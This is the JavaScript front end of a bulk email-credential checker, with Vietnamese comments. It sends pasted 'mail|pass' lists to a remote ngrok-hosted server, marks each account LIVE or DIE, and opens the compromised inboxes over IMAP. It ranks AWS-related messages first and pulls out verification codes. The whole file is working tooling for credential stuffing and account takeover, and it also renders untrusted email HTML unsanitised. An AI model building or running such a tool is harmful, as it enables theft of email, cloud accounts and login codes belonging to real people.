const checkBtn = document.getElementById('checkBtn');
const resultTbody = document.getElementById('result');
const modal = document.getElementById('mailModal');
const closeModal = document.querySelector('.close-modal');

// URL của Server Express
const API_URL = 'https://sherman-burlier-lashawna.ngrok-free.dev/api/check-account';

checkBtn.onclick = async () => {
    const listValue = document.getElementById('list').value;
    const lines = listValue.split('\n').filter(l => l.trim().includes('|'));
    
    if (lines.length === 0) return alert("Nhập list mail|pass!");
    
    resultTbody.innerHTML = ''; 

    // Hàm thực thi cho từng dòng
    const worker = async (line) => {
        const [rawEmail, rawPass] = line.split('|');
        const email = rawEmail.trim();
        const pass = rawPass.trim();
        const rowId = email.replace(/[^a-zA-Z0-9]/g, '');

        const row = resultTbody.insertRow();
        row.innerHTML = `
            <td><i class="fa-regular fa-circle-user"></i> ${email}</td>
            <td id="status-${rowId}"><i class="fa-solid fa-spinner fa-spin"></i> Đang chờ...</td>
            <td id="action-${rowId}">-</td>
        `;

        try {
            const res = await fetch(API_URL, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ email, pass, isAzureOnly: false })
            });
            const data = await res.json();
            
            const statusCell = document.getElementById(`status-${rowId}`);
            const actionCell = document.getElementById(`action-${rowId}`);

            if (data.success) {
                // if (data.hasAWS) {
                //     row.className = 'aws-row-highlight'; // Thêm class CSS nếu cần
                //     row.style.backgroundColor = '#fff3e0';
                //     statusCell.innerHTML = '<span style="color:#ef6c00;font-weight:bold;">🔥 AWS LIVE</span>';
                // } else {
                    statusCell.innerHTML = '<span style="color:#2ecc71;font-weight:bold;">✅ LIVE</span>';
                // }
                actionCell.innerHTML = `<button class="btn-view" onclick="viewEmails('${email}', '${pass.replace(/'/g, "\\'")}')">Xem thư</button>`;
            } else {
                statusCell.innerHTML = `<span style="color:#e74c3c;">❌ DIE</span>`;
            }
        } catch (e) {
            document.getElementById(`status-${rowId}`).innerHTML = '<span style="color:red">Lỗi kết nối</span>';
        }
    };

    // CHẠY THEO LUỒNG (Concurrency): 3 luồng cùng lúc
    const concurrency = 3;
    for (let i = 0; i < lines.length; i += concurrency) {
        const chunk = lines.slice(i, i + concurrency);
        // Chạy xong cụm này mới sang cụm tiếp theo
        await Promise.all(chunk.map(line => worker(line)));
    }
};

let currentEmails = []; // Dữ liệu gốc từ server
let displayedEmails = []; // Dữ liệu đã sort/filter đang hiện trên màn hình

async function viewEmails(email, pass) {
    modal.style.display = 'block';
    const listContainer = document.getElementById('mailListSidebar');
    listContainer.innerHTML = '<div style="padding:20px;text-align:center;"><i class="fa-solid fa-spinner fa-spin"></i> Tải thư...</div>';

    try {
        const res = await fetch(API_URL, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ email, pass, isAzureOnly: false })
        });
        const data = await res.json();

        if (data.success && data.emails) {
            currentEmails = data.emails;
            renderMailList(data.emails);
        } else {
            listContainer.innerHTML = `<div style="padding:20px;color:red;">Lỗi: ${data.error || 'IMAP Fail'}</div>`;
        }
    } catch (e) {
        listContainer.innerHTML = 'Lỗi kết nối server.';
    }
}

function renderMailList(emails) {
    const listContainer = document.getElementById('mailListSidebar');
    
    // Sắp xếp: AWS lên đầu, rồi đến thời gian mới nhất
    displayedEmails = [...emails].sort((a, b) => {
        if (a.hasAWS && !b.hasAWS) return -1;
        if (!a.hasAWS && b.hasAWS) return 1;
        return (b.timestamp || 0) - (a.timestamp || 0);
    });

    listContainer.innerHTML = displayedEmails.map((m, index) => {
        const awsStyle = m.hasAWS ? 'style="background-color: #fff3e0; border-left: 4px solid #fd7e14;"' : '';
        const awsBadge = m.hasAWS ? '<span class="badge" style="background:#fd7e14; color:white; margin-right:5px; font-size:10px; padding:2px 5px; border-radius:3px;">AWS</span>' : '';

        return `
            <div class="side-mail-item" id="mail-item-${index}" ${awsStyle} onclick="selectMail(${index})">
                <span class="side-subject">${awsBadge}${m.subject || '(Không tiêu đề)'}</span>
                <span class="side-from" style="display:block; font-size:11px; color:#666;">${m.from}</span>
                ${m.code ? `<div style="margin-top:5px;"><span class="badge" style="background:#e71d36; color:white; padding:2px 5px; border-radius:3px; font-size:10px;">CODE: ${m.code}</span></div>` : ''}
            </div>
        `;
    }).join('');
}

function selectMail(index) {
    // SỬA: Lấy dữ liệu từ displayedEmails để khớp với vị trí click
    const mail = displayedEmails[index];
    
    // Highlight item đang chọn
    document.querySelectorAll('.side-mail-item').forEach(el => el.style.borderRight = 'none');
    document.getElementById(`mail-item-${index}`).style.borderRight = '4px solid #007bff';

    document.getElementById('mailPreviewHeader').innerHTML = `
        <h3 style="margin:0 0 10px 0;">${mail.subject}</h3>
        <p style="margin:2px 0;"><strong>Từ:</strong> ${mail.from}</p>
        <p style="margin:2px 0;"><strong>Ngày:</strong> ${mail.date || 'Không rõ'}</p> 
    `;

    const content = mail.body || mail.text || "Thư này không có nội dung.";
    const frame = document.getElementById('mailFrame'); 
    
    if (frame) {
        const doc = frame.contentDocument || frame.contentWindow.document;
        doc.open();
        doc.write(content);
        doc.close();
    } else {
        document.getElementById('mailPreviewBody').innerHTML = content;
    }
}

function filterMails() {
    const keyword = document.getElementById('mailSearch').value.toLowerCase();
    const filtered = currentEmails.filter(m => 
        (m.subject && m.subject.toLowerCase().includes(keyword)) || 
        (m.from && m.from.toLowerCase().includes(keyword))
    );
    renderMailList(filtered);
}

closeModal.onclick = () => modal.style.display = 'none';
window.onclick = (event) => { if (event.target == modal) modal.style.display = 'none'; }